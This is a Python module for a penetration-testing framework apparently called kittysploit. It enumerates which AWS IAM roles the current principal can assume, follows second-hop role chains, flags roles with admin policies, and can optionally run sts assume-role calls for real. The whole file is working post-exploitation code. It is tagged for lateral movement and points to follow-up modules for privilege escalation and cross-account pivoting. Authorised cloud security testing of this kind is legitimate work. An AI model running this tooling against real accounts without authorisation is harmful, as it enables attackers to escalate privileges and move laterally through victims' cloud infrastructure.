#!/usr/bin/env python3
# -*- coding: utf-8 -*-

"""Map STS assume-role chains reachable from the current AWS principal."""

from __future__ import annotations

import json
from typing import Any, Dict, List, Optional, Set

from kittysploit import OptBool, OptInteger, OptString, Post, SessionType, print_error, print_info, print_status, print_success, print_table, print_warning


class Module(Post):
    __info__ = {
        "name": "AWS IAM Role Chain",
        "description": (
            "Enumerate IAM roles whose trust policies allow the current principal to call "
            "sts:AssumeRole; optional one-hop chains and dry-run assume tests."
        ),
        "author": "KittySploit Team",
        "session_type": SessionType.AWS,
        "tags": ["aws", "iam", "sts", "lateral-movement", "gather"],
        "agent": {
            "risk": "active",
            "approval_required": True,
            "produces": ["cloud_identity", "risk_signals"],
            "chain": {
                "suggested_followups": [
                    "listeners/aws/sts_assume_role",
                    "post/aws/pivot/cross_account_assume",
                    "post/aws/gather/iam_privesc_paths",
                    "post/aws/exploits/iam_escalate",
                ],
            },
        },
    }

    max_roles = OptInteger(120, "Maximum roles to inspect trust policies for", False)
    chain_depth = OptInteger(1, "Follow one additional assume hop from reachable roles (1-2)", False)
    test_assume = OptBool(False, "Attempt sts assume-role for each direct match (noisy)", False)
    export_json = OptString("", "Optional JSON export path (operator out dir)", False)

    def _aws_json(self, cmd: str) -> Optional[Dict[str, Any]]:
        out = (self.cmd_execute(cmd) or "").strip()
        if not out:
            return None
        try:
            return json.loads(out)
        except json.JSONDecodeError:
            return None

    def _caller(self) -> Optional[Dict[str, str]]:
        data = self._aws_json("aws sts get-caller-identity --output json 2>/dev/null")
        if not data:
            return None
        return {
            "arn": str(data.get("Arn") or ""),
            "account": str(data.get("Account") or ""),
            "user_id": str(data.get("UserId") or ""),
        }

    def _principal_match(self, statement: Dict[str, Any], caller: Dict[str, str]) -> bool:
        principal = statement.get("Principal")
        if principal == "*":
            return True
        if not isinstance(principal, dict):
            return False
        aws_entries = principal.get("AWS")
        if aws_entries is None:
            return False
        if isinstance(aws_entries, str):
            aws_entries = [aws_entries]
        if not isinstance(aws_entries, list):
            return False
        arn = caller.get("arn") or ""
        account = caller.get("account") or ""
        role_name = ""
        if ":assumed-role/" in arn:
            role_name = arn.split(":assumed-role/", 1)[1].split("/", 1)[0]
        elif ":role/" in arn:
            role_name = arn.split(":role/", 1)[1]
        user_name = arn.split(":user/", 1)[1] if ":user/" in arn else ""
        needles = {arn, f"arn:aws:iam::{account}:root"}
        if user_name:
            needles.add(f"arn:aws:iam::{account}:user/{user_name}")
        if role_name:
            needles.add(f"arn:aws:iam::{account}:role/{role_name}")
        for entry in aws_entries:
            ent = str(entry).strip()
            if ent in needles:
                return True
            if ent.endswith(":root") and ent.replace(":root", "") == f"arn:aws:iam::{account}":
                return True
        return False

    def _trust_allows_assume(self, doc: Any, caller: Dict[str, str]) -> bool:
        if not isinstance(doc, dict):
            return False
        for stmt in doc.get("Statement") or []:
            if not isinstance(stmt, dict):
                continue
            effect = str(stmt.get("Effect") or "").lower()
            if effect != "allow":
                continue
            action = stmt.get("Action") or []
            if isinstance(action, str):
                action = [action]
            actions = {str(a).lower() for a in action}
            if not any(a in ("sts:assumerole", "sts:*", "*") for a in actions):
                continue
            if self._principal_match(stmt, caller):
                return True
        return False

    def _list_roles(self, limit: int) -> List[Dict[str, Any]]:
        roles: List[Dict[str, Any]] = []
        token = ""
        while len(roles) < limit:
            cmd = "aws iam list-roles --output json 2>/dev/null"
            if token:
                cmd = f"aws iam list-roles --starting-token {json.dumps(token)} --output json 2>/dev/null"
            page = self._aws_json(cmd) or {}
            batch = page.get("Roles") or []
            if not isinstance(batch, list):
                break
            roles.extend([r for r in batch if isinstance(r, dict)])
            token = str(page.get("Marker") or "")
            if not page.get("IsTruncated") or not token:
                break
        return roles[:limit]

    def _role_admin_hint(self, role_name: str) -> str:
        attached = self._aws_json(
            f"aws iam list-attached-role-policies --role-name {json.dumps(role_name)} --output json 2>/dev/null"
        ) or {}
        for pol in attached.get("AttachedPolicies") or []:
            name = str((pol or {}).get("PolicyName") or "")
            if "AdministratorAccess" in name or "Admin" == name:
                return "admin_policy"
        return ""

    def _assumable_from(self, identity_arn: str) -> List[Dict[str, Any]]:
        caller = {"arn": identity_arn, "account": "", "user_id": ""}
        if ":iam::" in identity_arn:
            caller["account"] = identity_arn.split(":iam::", 1)[1].split(":", 1)[0]
        matches: List[Dict[str, Any]] = []
        for role in self._list_roles(int(self.max_roles or 120)):
            name = str(role.get("RoleName") or "")
            if not name:
                continue
            doc = role.get("AssumeRolePolicyDocument")
            if isinstance(doc, str):
                try:
                    doc = json.loads(doc)
                except json.JSONDecodeError:
                    doc = None
            if not self._trust_allows_assume(doc, caller):
                continue
            matches.append(
                {
                    "role_name": name,
                    "role_arn": str(role.get("Arn") or ""),
                    "admin_hint": self._role_admin_hint(name),
                }
            )
        return matches

    def run(self):
        caller = self._caller()
        if not caller or not caller.get("arn"):
            print_error("Could not resolve sts get-caller-identity")
            return self.module_result(success=False, error="caller identity unavailable")

        print_info("=" * 80)
        print_status("AWS IAM role chain")
        print_info(f"  Principal: {caller['arn']}")
        print_info(f"  Account:   {caller['account']}")

        direct = self._assumable_from(caller["arn"])
        if not direct:
            print_warning("No roles matched the current principal in trust policies (or access denied)")
        else:
            print_success(f"Directly assumable roles: {len(direct)}")
            print_table(
                ["Role", "ARN", "Admin hint"],
                [(r["role_name"], r["role_arn"][-50:], r["admin_hint"] or "—") for r in direct[:40]],
            )

        chains: List[Dict[str, Any]] = []
        depth = max(1, min(2, int(self.chain_depth or 1)))
        if depth >= 2:
            seen: Set[str] = set()
            for hop in direct[:15]:
                arn = hop.get("role_arn") or ""
                if not arn or arn in seen:
                    continue
                seen.add(arn)
                second = self._assumable_from(arn)
                if second:
                    chains.append({"via_role": arn, "next_roles": second[:10]})
            if chains:
                print_status(f"Second-hop chains (sample): {len(chains)}")
                for link in chains[:8]:
                    print_info(f"  via {link['via_role']}")
                    for nxt in link.get("next_roles") or []:
                        print_info(f"    -> {nxt.get('role_name')}")

        assumed: List[Dict[str, Any]] = []
        if self.test_assume:
            print_warning("test_assume enabled — calling sts assume-role")
            for role in direct[:5]:
                arn = role.get("role_arn") or ""
                if not arn:
                    continue
                out = self._aws_json(
                    "aws sts assume-role "
                    f"--role-arn {json.dumps(arn)} "
                    "--role-session-name kittysploit-chain-probe "
                    "--output json 2>/dev/null"
                )
                ok = bool(out and out.get("Credentials"))
                assumed.append({"role_arn": arn, "assumed": ok})
                print_info(f"  assume {role.get('role_name')}: {'ok' if ok else 'denied'}")

        payload = {
            "caller": caller,
            "direct_assumable": direct,
            "second_hop": chains,
            "assume_tests": assumed,
        }
        if self.export_json:
            path = str(self.export_json).lstrip("/")
            if self.write_out_dir(path, json.dumps(payload, indent=2), quiet=True):
                print_success(f"Exported to {self.output_dir_path(path)}")

        return self.module_result(success=True, data=payload)